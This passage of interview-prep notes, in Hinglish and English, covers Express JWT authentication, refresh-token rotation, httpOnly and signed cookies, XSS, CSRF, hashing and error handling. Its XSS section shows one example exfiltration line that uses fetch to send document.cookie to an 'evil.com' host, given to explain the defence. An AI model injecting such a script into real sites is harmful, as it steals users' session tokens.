Token ka signature                          = Xk3f9...
❌ Match nahi → 401 Invalid token

Naya sahi signature banane ke liye SECRET chahiye, jo sirf server ke paas hai. 🔐


const jwt = require('jsonwebtoken');
const JWT_SECRET = process.env.JWT_SECRET;   // lamba random secret, .env mein (code mein NAHI)

// ① LOGIN: token banao
app.post('/login', async (req, res) => {
  const { email, password } = req.body;
  const user = await User.findOne({ email });
  if (!user || !(await verifyPassword(password, user.passwordHash))) {
    return res.status(401).json({ error: 'Invalid email or password' });
  }

  const token = jwt.sign(
    { sub: String(user.id), role: user.role },   // payload: sirf zaroori, non-secret data
    JWT_SECRET,
    { expiresIn: '15m', issuer: 'myapp', audience: 'myapp-api' }
  );
  res.json({ token });
});

// ② MIDDLEWARE: har protected request pe verify
function authenticate(req, res, next) {
  const header = req.headers.authorization || '';
  const token = header.startsWith('Bearer ') ? header.slice(7) : null;
  if (!token) return res.status(401).json({ error: 'Token missing' });

  try {
    req.user = jwt.verify(token, JWT_SECRET, {
      algorithms: ['HS256'],          // ✅ algorithm fix karo (security)
      issuer: 'myapp',
      audience: 'myapp-api',
    });
    next();
  } catch (err) {
    const msg = err.name === 'TokenExpiredError' ? 'Token expired' : 'Invalid token';
    res.status(401).json({ error: msg });
  }
}

// ③ PROTECTED ROUTE
app.get('/api/orders', authenticate, async (req, res) => {
  const orders = await Order.find({ userId: req.user.sub });   // token se user ID
  res.json(orders);
});


React side:

await fetch('/api/orders', {
  headers: { Authorization: `Bearer ${token}` },
});

jwt.verify andar kya check karta hai:

Token ke 3 hisse hain?
Signature dobara calculate karke match kiya ✅
exp nikal to nahi gaya? ⏰
nbf, iss, aud (agar diye) sahi hain?





⚠️ JWT ki problems (aur solutions)
Problem 1: logout / revoke mushkil hai

Token expire hone tak valid hai. User ne logout kiya, ya password badla, ya account ban hua, phir bhi purana token chalega. 😬

Solution: Access token + Refresh token ⭐

token kahan store karein? 🔐
Jagah	Khatra
localStorage	❌ XSS: koi malicious script localStorage.getItem('token') se chura sakti hai
httpOnly cookie	✅ JavaScript padh hi nahi sakti (XSS se safe), lekin CSRF protection chahiye (SameSite)
Memory (React state)	✅ Safe, lekin page refresh pe chala jaata hai (refresh token cookie se wapas lo)

Common secure pattern:

// Refresh token → httpOnly cookie
res.cookie('refreshToken', refreshToken, {
  httpOnly: true,      // JS nahi padh sakti
  secure: true,        // sirf HTTPS
  sameSite: 'strict',  // CSRF se bachav
  maxAge: 7 * 24 * 60 * 60 * 1000,
});
// Access token → JSON response → React memory mein
```
# Access token vs Refresh token?
An access token is a short-lived credential used to access protected resources, while a refresh token is a longer-lived credential used to obtain a new access token after the current access token expires.
```js



Access token: har API request ke saath jaata hai aur batata hai ki user kaun hai. Chhoti life, jaise 15 minute.
Refresh token: sirf naya access token lene ke kaam aata hai. Lambi life, jaise 7 din.


                        LOGIN
                            ↓
        ┌─────────┴─────────┐
        ↓                                      ↓
    Access Token                   Refresh Token
    15 minutes                        longer-lived 7day
            ↓                                 ↓
    /profile                             /refresh
    /orders                                ↓
    /users                         New Access Token


    Hotel jaisa socho: access token room key hai jo jaldi expire hoti hai. Refresh token booking slip hai, jise reception par dikhakar nayi key milti hai.



Do token kyun?

Access token har request mein jaata hai, aur JWT ko expiry se pehle cancel karna mushkil hai. Sirf ek token ho to dono taraf problem hai:

Lambi life: chori hua to attacker kai din tak use karega.
Chhoti life: user ko har 15 minute mein login karna padega.

Do token se security bhi milti hai aur user ko baar-baar login bhi nahi karna padta.

Poora flow
User login karta hai, aur server dono token deta hai.
React har request mein access token bhejta hai.
Access token expire hota hai, to server 401 deta hai.

React /refresh call karta hai, aur browser refresh token wali cookie bhejta hai.
Server use check karke naya access token deta hai.
React purani request dobara bhejta hai. User ko kuch pata nahi chalta.
Refresh token bhi expire ho jaaye, to user ko dobara login karna padta hai.


app.post('/refresh', async (req, res) => {
  try {
    const token = req.cookies.refreshToken;               // cookie-parser chahiye
    const { userId } = jwt.verify(token, process.env.REFRESH_SECRET);

    if (!(await isTokenActive(userId, token))) {          // aapka DB check
      return res.status(401).json({ error: 'Please log in again' });
    }

    const accessToken = jwt.sign({ userId }, process.env.ACCESS_SECRET, { expiresIn: '15m' });
    res.json({ accessToken });
  } catch {
    res.status(401).json({ error: 'Please log in again' });
  }
});

Logout par refresh token DB se hatao aur cookie clear karo.

Senior-level point: rotation. Har refresh par naya refresh token do aur purana band kar do. Purana token dobara use ho, to samjho shayad chori hua hai, aur user ke sessions band kar do.



"An access token is short-lived and is sent with every API request. A refresh token is long-lived and is used only to get a new access token. We use two tokens to balance security and user experience: a stolen access token expires quickly, and the user doesn't have to log in again and again. I store the refresh token in an HttpOnly cookie, and the server can revoke it."





Agar refresh token se access token mil hi jaata hai, to har API par refresh token hi kyun nahi bhejte?
Refresh token ko localStorage ke bajay HttpOnly cookie mein kyun rakhte hain?


"A refresh token is long-lived, so if we sent it with every request, it would have more chances to be stolen, and the attacker could use it for days. An access token expires in minutes, so the damage is limited. That's why we send the refresh token only to the refresh endpoint."


The more often a token is sent, the more chances it has to leak, for example through server logs or a badly configured proxy. The access token goes with every request, so we keep it short-lived. The refresh token goes only to /refresh, so it is exposed much less.


Refresh tokens are usually checked in the database so they can be revoked. Using one on every API call would mean a database lookup every time. An access token JWT can be verified with just its signature.



🔐 Security points
Refresh token rotation: har refresh pe naya token do aur purana delete karo. Agar purana token dobara aaye, to iska matlab chori hui hai, aur us user ke saare refresh tokens revoke kar do (reuse detection).
DB mein hash rakho, asli token nahi (DB leak ho jaaye to bhi kaam ka nahi).
Refresh token httpOnly + secure + sameSite cookie mein, aur path: '/auth' taaki sirf auth routes pe jaaye.
Access aur refresh ke alag secrets.
Password change / account ban → us user ke saare refresh tokens delete.
Kai tabs ek saath refresh karein to race condition ho sakti hai, isliye frontend mein ek hi refresh request chalao (shared promise).



Poora flow 🔄
① LOGIN
React ── POST /login {email, password} ──► Server
       ◄── accessToken (JSON) + refreshToken (httpOnly cookie) ──

② NORMAL API CALLS (15 min tak)
React ── GET /api/orders  Authorization: Bearer <access> ──► ✅ 200

③ ACCESS TOKEN EXPIRE
React ── GET /api/orders ──► ❌ 401 "Token expired"

④ REFRESH (user ko pata bhi nahi chalta)
React ── POST /auth/refresh (cookie khud jaati hai) ──► Server
                                     DB check: token valid? revoke to nahi?
       ◄── NAYA accessToken + NAYA refreshToken (rotation) ──
React ── original request dobara ──► ✅ 200

⑤ LOGOUT
React ── POST /auth/logout ──► Server: DB se refresh token DELETE, cookie clear
       → access token max 15 min mein khud mar jaayega ✅
5. Server code (Express)
const jwt = require('jsonwebtoken');
const crypto = require('node:crypto');

const createAccessToken = (user) =>
  jwt.sign({ sub: String(user.id), role: user.role }, process.env.ACCESS_SECRET, { expiresIn: '15m' });

const hash = (t) => crypto.createHash('sha256').update(t).digest('hex');   // DB mein hash rakho, asli token nahi

const cookieOpts = { httpOnly: true, secure: true, sameSite: 'strict', path: '/auth', maxAge: 7 * 864e5 };

async function issueTokens(res, user) {
  const refreshToken = crypto.randomBytes(48).toString('hex');            // random, lamba
  await RefreshToken.create({ userId: user.id, tokenHash: hash(refreshToken),
                              expiresAt: new Date(Date.now() + 7 * 864e5) });
  res.cookie('refreshToken', refreshToken, cookieOpts);
  return createAccessToken(user);
}

// ① Login
app.post('/auth/login', async (req, res) => {
  const user = await verifyCredentials(req.body.email, req.body.password);
  if (!user) return res.status(401).json({ error: 'Invalid credentials' });
  res.json({ accessToken: await issueTokens(res, user) });
});

// ④ Refresh + ROTATION
app.post('/auth/refresh', async (req, res) => {
  const token = req.cookies.refreshToken;                                 // cookie-parser chahiye
  if (!token) return res.status(401).json({ error: 'No refresh token' });

  const saved = await RefreshToken.findOne({ tokenHash: hash(token) });
  if (!saved || saved.expiresAt < new Date()) return res.status(401).json({ error: 'Invalid refresh token' });

  await saved.deleteOne();                                                // purana khatam (rotation)
  const user = await User.findById(saved.userId);
  res.json({ accessToken: await issueTokens(res, user) });               // naya access + naya refresh
});

// ⑤ Logout
app.post('/auth/logout', async (req, res) => {
  const token = req.cookies.refreshToken;
  if (token) await RefreshToken.deleteOne({ tokenHash: hash(token) });
  res.clearCookie('refreshToken', cookieOpts).status(204).end();
});
6. React side: auto refresh (axios interceptor)
let accessToken = null;   // memory mein (localStorage nahi)

api.interceptors.request.use((config) => {
  if (accessToken) config.headers.Authorization = `Bearer ${accessToken}`;
  return config;
});

api.interceptors.response.use(null, async (error) => {
  const original = error.config;
  if (error.response?.status === 401 && !original._retry) {
    original._retry = true;                                   // infinite loop se bachav
    const { data } = await axios.post('/auth/refresh', {}, { withCredentials: true });
    accessToken = data.accessToken;
    return api(original);                                     // original request dobara
  }
  return Promise.reject(error);
});

Page refresh hone pe memory khaali ho jaati hai, to app start hote hi ek baar /auth/refresh call karo. Cookie abhi bhi hai, to naya access token mil jaayega.
```
```js
const jwt = require("jsonwebtoken");

app.post("/login", (req, res) => {
  const user = {
    id: 101,
    role: "admin"
  };

  // Short-lived
  const accessToken = jwt.sign(
    {
      userId: user.id,
      role: user.role
    },
    process.env.ACCESS_SECRET,
    {
      expiresIn: "15m"
    }
  );

  // Long-lived
  const refreshToken = jwt.sign(
    {
      userId: user.id
    },
    process.env.REFRESH_SECRET,
    {
      expiresIn: "7d"
    }
  );

  res.json({
    accessToken,
    refreshToken
  });
});
```

# Where to Store JWT Token?
For browser applications, a common secure approach is to keep refresh tokens in Secure, HttpOnly cookies and use short-lived access tokens for API authorization, preferably kept in memory rather than persistent browser storage.

JavaScript  does not  directly read  HttpOnly cookie  , which helps reduce token theft through XSS.
```js
Refresh Token → HttpOnly Secure Cookie
Access Token → Short-lived + memory

keep the access token in memory (a JavaScript variable or React state) and the refresh token in an httpOnly, Secure, SameSite cookie. Avoid localStorage for tokens whenever you can.




```

# What is HTTP-only cookie ?
An HttpOnly cookie is a browser cookie with the HttpOnly attribute that prevents client-side JavaScript from accessing it, while the browser can still send it with applicable HTTP requests.
```js
res.cookie("refreshToken", token, {
  httpOnly: true,
  secure: true, //Secure cookie ko sirf HTTPS connection par send hone ke liye restrict karta hai. (in Production)
//   SameSite control karta hai ki browser cross-site requests mein cookie kab send kare.
  sameSite: "lax",
  maxAge: 7 * 24 * 60 * 60 * 1000
});

XSS (Cross-Site Scripting): the attacker gets their own JavaScript running inside your website, in the victim's browser. Whatever your site's code can do, their script can do too.
CSRF (Cross-Site Request Forgery): the attacker's separate website makes the victim's browser send a request to your site. The browser attaches your site's cookies automatically, so the request looks like it came from the user.

XSS = attacker's code runs ON your site. CSRF = attacker's site sends requests TO your site.



httpOnly cookie ek aisi cookie hai jo browser rakhta hai aur har request ke saath server ko bhejta hai, lekin JavaScript use padh nahi sakti (document.cookie mein dikhti hi nahi).

Note: naam "httpOnly" hai, "https only" nahi. Matlab hai "sirf HTTP requests ke liye, JS ke liye nahi". HTTPS-only wala kaam alag flag Secure karta hai (neeche dekho).


Normal cookie vs httpOnly cookie
// Server ne do cookies set ki
res.cookie('theme', 'dark');                                   // normal
res.cookie('refreshToken', 'abc123', { httpOnly: true });      // httpOnly
Set-Cookie: theme=dark
Set-Cookie: refreshToken=abc123; HttpOnly

Browser console mein:

document.cookie;   // 'theme=dark'   ← refreshToken DIKHA HI NAHI ✅

Lekin request mein dono jaati hain:


POST /auth/refresh
Cookie: theme=dark; refreshToken=abc123


Kyun zaroori hai? XSS 🔐

Maan lo aapki site pe XSS bug hai aur hacker ki script chal gayi:

fetch('https://evil.com/steal?c=' + document.cookie);
Token normal cookie ya localStorage mein hai → chori 😱 Hacker apne computer se aapke account mein ghus jaayega.
Token httpOnly cookie mein hai → document.cookie mein token hai hi nahi → chori nahi hua ✅

⚠️ Limit: httpOnly token ki chori rokta hai, XSS ko nahi. Script page pe chal rahi hai to woh aapki site pe requests bhej sakti hai (cookie apne aap judegi). Isliye XSS ko bhi rokna zaroori hai (escape, CSP).


res.cookie('refreshToken', token, {
  httpOnly: true,                  // JS nahi padh sakti → XSS se token chori nahi
  secure: true,                    // SIRF HTTPS pe jaayegi → network pe chori nahi ("https only" yahi hai)
  sameSite: 'strict',              // doosri site se request pe nahi jaayegi → CSRF se bachav
  path: '/auth',                   // sirf /auth/* routes pe jaayegi
  maxAge: 7 * 24 * 60 * 60 * 1000, // 7 din (ms mein); nahi diya to browser band hote hi khatam
  // domain: '.myapp.com',         // subdomains pe bhi bhejni ho to
});


cookieParser() nahi lagaya to kya hoga?

Short answer: req.cookies undefined rahega. Cookie request mein aa to rahi hai, lekin Express use khud parse nahi karta.

const app = express();
// app.use(cookieParser());   ← nahi lagaya

app.post('/auth/refresh', (req, res) => {
  console.log(req.cookies);                // undefined
  const token = req.cookies.refreshToken;  // 💥 TypeError: Cannot read properties of undefined (reading 'refreshToken')
});

Optional chaining lagaya ho to crash nahi hoga, lekin token nahi milega:

const token = req.cookies?.refreshToken;   // undefined → hamesha 401 "No token" 😕

User logged in hone ke baad bhi baar baar logout ho jaayega, aur bug dhoondhna mushkil hoga.

Cookie asal mein kahan hoti hai?

Browser cookie ek header mein bhejta hai, jo ek raw string hai:

Cookie: theme=dark; refreshToken=abc123; lang=hi
req.headers.cookie;   // 'theme=dark; refreshToken=abc123; lang=hi'   ← yeh hamesha hota hai

cookieParser() is string ko object mein badal deta hai:

req.cookies;   // { theme: 'dark', refreshToken: 'abc123', lang: 'hi' }

Yahi kaam express.json() body ke liye karta hai (req.body). Express parsing khud nahi karta, middleware karta hai.

Bina library ke (manual)
function getCookie(req, name) {
  const pairs = (req.headers.cookie || '').split('; ');
  for (const pair of pairs) {
    const [key, ...rest] = pair.split('=');
    if (key === name) return decodeURIComponent(rest.join('='));
  }
  return undefined;
}

const token = getCookie(req, 'refreshToken');   // 'abc123'

Kaam chal jaayega, lekin cookie-parser encoding aur edge cases sambhalta hai, isliye wahi use karo.




Signed cookies kya hain?

Ek line mein: signed cookie ek aisi cookie hai jiske saath server ek signature (HMAC) jod deta hai, taaki koi user ya hacker cookie ki value badle to server ko turant pata chal jaaye.

Signed = tamper-proof, lekin chhupa hua nahi. Value padhi ja sakti hai, bas badli nahi ja sakti. (Bilkul JWT jaisa!)


Problem: normal cookie badli ja sakti hai 😈
res.cookie('role', 'user');

User DevTools → Application → Cookies mein jaake role=user ko role=admin kar deta hai.

if (req.cookies.role === 'admin') { /* 😱 admin ban gaya */ }

Cookie client ke paas hai, aur client pe kabhi bharosa mat karo.


Solution: signed cookie 🔏
const cookieParser = require('cookie-parser');
app.use(cookieParser(process.env.COOKIE_SECRET));   // ① secret do

app.post('/login', (req, res) => {
  res.cookie('userId', '42', { signed: true, httpOnly: true, secure: true, sameSite: 'strict' });   // ② signed: true
  res.json({ ok: true });
});

app.get('/me', (req, res) => {
  const userId = req.signedCookies.userId;   // ③ req.cookies NAHI, req.signedCookies
  if (!userId) return res.status(401).json({ error: 'Invalid or missing cookie' });
  res.json({ userId });
});
```

# What is CORS kya hai?
CORS is a browser security mechanism that uses HTTP headers to control whether a web page from one origin is allowed to access resources from another origin.

```js
// npm i cors
const express = require("express");
const cors = require("cors");

const app = express();

app.use(cors({
  origin: "http://localhost:5173"
}));

app.get("/users", (req, res) => {
  res.json({ message: "Users data" });
});

app.listen(3000);
```
# What is XSS?
XSS (Cross-Site Scripting) is a web security vulnerability where an attacker injects malicious client-side script into a trusted web page, causing it to execute in another user's browser.

Prevention: escape/encode output (React does this by default), never insert untrusted HTML (`innerHTML`, `dangerouslySetInnerHTML`) without sanitizing (e.g. DOMPurify), use a Content-Security-Policy header (Helmet), and keep tokens in HttpOnly cookies so injected scripts can't read them.

# What is CSRF?
CSRF is an attack where a malicious site tricks an authenticated user's browser into sending an unintended request to another trusted website using the user's existing credentials.

CSRF se protection

Common techniques:

SameSite cookies
CSRF tokens
Origin/Referer validation where appropriate
Proper authentication architecture
```js
res.cookie("session", sessionId, {
  httpOnly: true,
  secure: true,
  sameSite: "lax"
});

XSS
→ Attacker ka JavaScript
→ Victim ke website context mein execute

CSRF
→ Victim ke browser se
→ Trusted website par unwanted request
```

# What is HTTP vs HTTPS?
HTTP is an application-layer protocol for transferring data between clients and servers, while HTTPS is HTTP transmitted over TLS, providing encryption, server authentication, and data integrity.

HTTP = Communication
HTTPS = Communication + TLS Security

```js

HTTP (HyperText Transfer Protocol) is the protocol browsers and servers use to exchange data. It sends everything as plain text, so anyone on the network (public Wi-Fi, the ISP, a router) can read or change it.

HTTPS (HTTP Secure) is HTTP over TLS encryption. The data is encrypted, the server's identity is verified with a certificate, and the data can't be altered in transit.

HTTPS gives three guarantees: confidentiality (nobody can read the data), integrity (nobody can change it), and authentication (you're talking to the real server).

HTTP sends data in plain text over port 80, while HTTPS is HTTP over TLS on port 443. It encrypts traffic, verifies the server with a certificate, and prevents tampering, so any login, token or personal data must use HTTPS." 🎯
```


## Process, Errors & Security

# What is Node.js process ?
The Node.js process object provides information about and control over the current Node.js runtime process, including environment variables, command-line arguments, process information, and process termination.

process.env provides access to environment variables available to the Node.js process, commonly used for configuration and secrets.

process.argv is a Node.js array that contains the command-line arguments passed to the running Node.js process.
```js
[
  "node",
  "app.js",
  "Priti",
  "25"
]
```
process.exit() immediately terminates the process, so pending asynchronous operations may not finish. In production code, graceful shutdown is often preferred when possible.
```js

console.log("Starting...");//Starting...
process.exit(1);//Generally indicates:  Error / Failure  → process stops HERE
// process.exit(0); //Generally indicates:  Success (never reached in this example)
console.log("This will not execute");
console.log(process);
console.log(process.pid);
console.log(process.platform);
console.log(process.version);
console.log(process.env);
console.log(process.argv);
// console.log(process.exit());
```


# What is Password hashing ?
Password hashing is the process of converting a plain-text password into a one-way, irreversible hash value so that the original password does not need to be stored in the database.
```js
const bcrypt = require("bcrypt");

const password = "mypassword";

const hash = await bcrypt.hash(password, 10);

console.log(hash);//$2b$10$N9qo8uLOickgx2ZMRZoMye...  (different every time because of the random salt)

// Compare password
const isMatch = await bcrypt.compare(
  "mypassword",
  hash
);

console.log(isMatch);//true
```

# What is  bcrypt ? 
bcrypt is a password-hashing algorithm designed to securely hash passwords using a computational cost factor and a unique salt.


"bcrypt is a password-hashing algorithm designed to be slow and adaptive. Passwords are never stored in plain text or encrypted, only as one-way hashes; at login we hash the submitted password again and compare. Fast hashes like SHA-256 are unsuitable because attackers can try billions of guesses per second on GPUs, while bcrypt's cost factor, for example 12, meaning 2 to the power 12 rounds, makes each guess expensive, and the cost can be raised as hardware improves. A salt is a random value added to each password before hashing, so identical passwords produce different hashes and precomputed rainbow tables become useless. The salt isn't secret; bcrypt embeds the version, cost, salt and hash in one string, so bcrypt.compare can extract them. In Node I use the async bcrypt.hash and bcrypt.compare, which run on the libuv thread pool, return a generic error on failed logins, and add rate limiting. Alternatives are scrypt, which is built into Node's crypto module, and Argon2id, which OWASP currently recommends."


"One-way hashing transforms input of any size into a fixed-length digest that can't feasibly be reversed. A good hash function is deterministic, so the same input always gives the same output; it has the avalanche effect, where a tiny change produces a completely different hash; and it's collision-resistant. Because information is compressed and mixed, the only attack is guessing inputs and comparing hashes. Unlike encryption, there's no key and no way to get the original back, and unlike encoding such as Base64, it isn't reversible at all. It's used for verifying data without storing it: password storage with slow, salted algorithms like bcrypt or Argon2, file and package integrity checks like npm's integrity field, Git commit IDs, ETags, and as a building block for HMACs and signatures."



```js
Encoding = data ka format badalna, taaki system use sahi se bhej/padh sake. Security nahi. Koi bhi wapas kar sakta hai.
Encryption = data chhupana. Sirf key wala wapas padh sakta hai.
Hashing = data ka fingerprint banana. Wapas kabhi nahi, sirf verify kar sakte ho.
Encoding:    'Vinay'  ⇄  'VmluYXk='          (koi bhi, bina key ke)
Encryption:  'Vinay'  ⇄  '8f3a1c...'  🔑     (sirf key se)
Hashing:     'Vinay'  →  'b3e7d0...'  ❌←    (wapas nahi)

const encoded = Buffer.from('Vinay@123').toString('base64');   // 'VmluYXlAMTIz'
Buffer.from(encoded, 'base64').toString();                     // 'Vinay@123'   ← bina key wapas!

encodeURIComponent('a b&c');   // 'a%20b%26c'   (URL mein safe bhejne ke liye)
decodeURIComponent('a%20b%26c'); // 'a b&c'
Kyun: binary data (image) ko text mein bhejna, ya special characters URL/JSON mein safe rakhna.

🅱️ Encryption (AES-256-GCM)
const crypto = require('node:crypto');
const key = crypto.randomBytes(32);   // 🔑 secret key (real app mein env / secret manager se)

function encrypt(text) {
  const iv = crypto.randomBytes(12);                              // har baar naya
  const cipher = crypto.createCipheriv('aes-256-gcm', key, iv);
  const data = Buffer.concat([cipher.update(text, 'utf8'), cipher.final()]);
  return { iv, data, tag: cipher.getAuthTag() };                  // tag = tampering check
}

function decrypt({ iv, data, tag }) {
  const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv);
  decipher.setAuthTag(tag);
  return Buffer.concat([decipher.update(data), decipher.final()]).toString('utf8');
}

const secret = encrypt('Card: 4111-1111-1111-1111');
decrypt(secret);   // 'Card: 4111-1111-1111-1111'   ← key se hi wapas
Kyun: data baad mein padhna hai, lekin beech mein koi aur na padh sake.

🅲 Hashing
crypto.createHash('sha256').update('Vinay@123').digest('hex');   // '...' 64 chars, wapas nahi

// Passwords ke liye slow + salted:
const hash = await bcrypt.hash('Vinay@123', 12);
await bcrypt.compare('Vinay@123', hash);   // true ✅ (verify, decrypt nahi)
Kyun: original kabhi chahiye hi nahi, sirf check karna hai ki “same hai ya nahi”.


"They solve different problems. Encoding, like Base64 or URL encoding, only changes the representation of data so systems can transmit it safely. It's reversible by anyone without a key, so it provides no security; a JWT payload, for example, is just Base64URL-encoded. Encryption, like AES-GCM or RSA, protects confidentiality: data is transformed with a key and can only be read back by someone with the right key, so it's used for HTTPS, stored card numbers or personal data. Hashing, like SHA-256 or bcrypt, is one-way: it produces a fixed-length digest that can't be reversed, and we verify by hashing again and comparing. It's used for integrity checks and password storage, where passwords should be hashed with a slow, salted algorithm like bcrypt or Argon2, never encrypted, because a leaked key would expose every password. The rule: encode for format, encrypt when you need the data back secretly, hash when you only need to verify."
```

# What is Salt ?
A salt is a unique, randomly generated value added to a password before hashing to make password hashes harder to crack and prevent identical passwords from producing identical hashes.

With bcrypt you don't store the salt separately — it is embedded inside the hash string (`$2b$10$<22-char salt><hash>`), and `bcrypt.compare()` reads it from there. The `10` is the cost factor (2^10 rounds); higher = slower = harder to brute-force.



# What are  types of Errors in Node.js  ?
Common Node.js errors include syntax errors, runtime errors, logical errors, and operational errors. Syntax errors prevent code from being parsed, runtime errors occur during execution, logical errors produce incorrect results, and operational errors arise from expected external/runtime conditions.

Node.js Errors
│
├── Syntax Error
│      → Code syntax wrong
│
├── Runtime Error
│      → Execution ke time error
│
├── Logical Error
│      → Code runs, result wrong
│
└── Operational Error
       → External/runtime condition problem


# Operational vs programmer errors?
An operational error is an expected runtime problem caused by external conditions, not necessarily by a bug in the program's logic.
Database connection failed
File not found
Network timeout
Invalid user input
API unavailable
Port already in use


Operational errors are expected problems at runtime in correct code: bad input, a missing record, a network timeout, a full disk. You handle them.
Programmer errors are bugs in the code: calling undefined as a function, a typo, wrong logic. You fix them, and at runtime the safest move is usually to log, fail, and restart.

```js
fs.readFile("data.txt", (err, data) => {
  if (err) {
    console.log("File not found");
    return;
  }
});


Handling operational errors
class AppError extends Error {
  constructor(message, statusCode) {
    super(message);
    this.statusCode = statusCode;
    this.isOperational = true;   // 👈 mark it as expected
  }
}

app.get('/products/:id', async (req, res) => {
  const product = await Product.findById(req.params.id);
  if (!product) throw new AppError('Product not found', 404);   // operational
  res.json(product);
});

// Retry for transient failures
async function fetchWithRetry(url, tries = 3) {
  for (let i = 1; i <= tries; i++) {
    try {
      return await fetch(url);
    } catch (err) {
      if (i === tries) throw err;
      await new Promise((r) => setTimeout(r, 2 ** i * 100));   // backoff
    }
  }
}
The central error handler tells them apart
app.use((err, req, res, next) => {
  if (err.isOperational) {
    return res.status(err.statusCode).json({ error: err.message });   // safe to show
  }

  // Programmer error: log everything, show nothing internal
  console.error('BUG:', err);
  res.status(500).json({ error: 'Something went wrong' });
});
Last line of defence for bugs
process.on('uncaughtException', (err) => {
  console.error('Uncaught exception, shutting down:', err);
  process.exit(1);   // state can't be trusted → let PM2 / Docker / Kubernetes restart it
});

process.on('unhandledRejection', (reason) => {
  console.error('Unhandled rejection:', reason);
  throw reason;      // treat as uncaughtException
});

In a real server, close the HTTP server gracefully first (stop accepting requests, finish in-flight ones), then exit.


Why not just catch everything and keep going?

After a programmer error, you don't know what state the app is in: a half-updated object, a leaked DB connection, a lock never released, a listener registered twice. Continuing can cause wrong data, memory leaks or security holes. A clean restart is safer, and a process manager makes it take about a second.

That's why try/catch around everything to "prevent crashes" is an anti-pattern. It hides bugs instead of fixing them.
```
A programmer error is a bug caused by incorrect code, logic, assumptions, or misuse of an API.
```js
const user = null;

console.log(user.name);
// TypeError
```


"Operational errors are expected runtime failures that can happen even when the code is correct, like invalid user input, a resource that doesn't exist, a database timeout or a third-party API being down. Programmer errors are bugs in the code itself, like reading a property of undefined, a typo in a variable name, a missing await, or wrong logic. The difference matters because of how we respond. Operational errors are handled: we return a meaningful 4xx or 5xx response, retry transient failures, or fall back, and I mark them with a custom AppError class carrying a status code and an isOperational flag. Programmer errors can't be handled meaningfully, so the central error handler logs them and returns a generic 500 without internal details. For uncaught exceptions, the process should shut down gracefully and be restarted by PM2 or Docker, because its state may be corrupted. Then we fix the bug."

# How do you handle errors in express 
In a production Express application, I use custom AppError for operational errors, an asyncHandler to forward rejected promises, JWT middleware for authentication, a 404 middleware for unknown routes, and a centralized global error handler to return consistent error responses.


“I centralise it. First, I make sure every error reaches Express’s next: sync throws are caught automatically, and for async code Express 5 forwards rejected promises, while in Express 4 I use an async wrapper or try/catch with next(err). Errors from timers or event callbacks I pass to next manually. Controllers throw a custom AppError with a status code, an error code and an isOperational flag, and input is validated with zod at the boundary. After the routes I register a 404 handler and then a single error-handling middleware with four parameters. It maps known library errors, like invalid JSON, expired JWTs or duplicate keys, to the right 4xx codes, logs server errors with request context, and returns a consistent JSON format. Operational errors show their message, while bugs get a generic 500 with no stack trace in production, and if headers were already sent it delegates to Express’s default handler. Outside the request cycle, unhandledRejection and uncaughtException handlers log the error, shut down gracefully and let PM2 or Docker restart the process. On top of that I use structured logging, error monitoring like Sentry, and retries with timeouts for external services.”
```js
// Express 4 helper
const asyncHandler = (fn) => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);
Layer 2: throw meaningful errors
A custom class carries the status code and marks the error as operational (expected):

class AppError extends Error {
  constructor(message, statusCode = 500, code = 'INTERNAL_ERROR') {
    super(message);
    this.statusCode = statusCode;
    this.code = code;
    this.isOperational = true;
  }
}

// Controllers just throw
exports.getProduct = async (req, res) => {
  const product = await productService.findById(req.params.id);
  if (!product) throw new AppError('Product not found', 404, 'NOT_FOUND');
  res.json(product);
};
Validate input at the edge (zod or joi) so bad input becomes a 400/422, not a crash deep inside.

Layer 3: a 404 handler, then one central error handler (registered last)
app.use((req, res, next) => next(new AppError(`Route ${req.originalUrl} not found`, 404, 'NOT_FOUND')));

app.use((err, req, res, next) => {                       // 4 params = error handler
  if (res.headersSent) return next(err);                 // response already started

  // Map known library errors to proper codes
  if (err.type === 'entity.parse.failed') err = new AppError('Invalid JSON', 400, 'BAD_JSON');
  if (err.name === 'TokenExpiredError') err = new AppError('Token expired', 401, 'TOKEN_EXPIRED');
  if (err.code === 11000) err = new AppError('Already exists', 409, 'DUPLICATE');

  const status = err.statusCode || 500;
  if (status >= 500) logger.error({ err, url: req.originalUrl, method: req.method });   // with context

  res.status(status).json({
    error: {
      code: err.code || 'INTERNAL_ERROR',
      message: err.isOperational ? err.message : 'Something went wrong',   // hide bug details
      ...(process.env.NODE_ENV !== 'production' && { stack: err.stack }),
    },
  });
});
This gives the frontend one consistent error format, correct status codes, and no stack traces or SQL leaking in production.

Layer 4: the process level, outside the request cycle
process.on('unhandledRejection', (reason) => { throw reason; });
process.on('uncaughtException', (err) => {
  logger.fatal(err);
  server.close(() => process.exit(1));        // graceful shutdown → PM2/Docker restarts it
  setTimeout(() => process.exit(1), 10_000).unref();
});
A programmer error means the app’s state can’t be trusted, so it restarts instead of carrying on.

Layer 5: operations
Logging with request IDs (pino or winston) and monitoring/alerts (Sentry, Datadog)
Retries with backoff and timeouts for flaky dependencies (operational errors)
Rate limiting and health checks

🗣️ Interview answer
“I centralise it. First, I make sure every error reaches Express’s next: sync throws are caught automatically, and for async code Express 5 forwards rejected promises, while in Express 4 I use an async wrapper or try/catch with next(err). Errors from timers or event callbacks I pass to next manually. Controllers throw a custom AppError with a status code, an error code and an isOperational flag, and input is validated with zod at the boundary. After the routes I register a 404 handler and then a single error-handling middleware with four parameters. It maps known library errors, like invalid JSON, expired JWTs or duplicate keys, to the right 4xx codes, logs server errors with request context, and returns a consistent JSON format. Operational errors show their message, while bugs get a generic 500 with no stack trace in production, and if headers were already sent it delegates to Express’s default handler. Outside the request cycle, unhandledRejection and uncaughtException handlers log the error, shut down gracefully and let PM2 or Docker restart the process. On top of that I use structured logging, error monitoring like Sentry, and retries with timeouts for external services.”
```


```js
Graceful shutdown kya hai?

Ek line mein: graceful shutdown ka matlab hai server ko achanak maarne ke bajaye aaram se band karna. Nayi requests lena band karo, jo requests chal rahi hain unhe poora hone do, DB aur doosre connections saaf band karo, aur phir process exit karo.

❌ Abrupt (process.exit / kill -9):  chalti requests beech mein kati 💥, half-saved data, users ko errors
✅ Graceful:                          nayi requests band → chalti poori → connections band → exit 👋



const express = require('express');
const mongoose = require('mongoose');
const app = express();

let isShuttingDown = false;

// Shutdown ke time naye requests ko politely mana karo
app.use((req, res, next) => {
  if (isShuttingDown) {
    res.set('Connection', 'close');
    return res.status(503).json({ error: 'Server is restarting, please retry' });
  }
  next();
});

// Health check: load balancer ko batao ki ab traffic mat bhejo
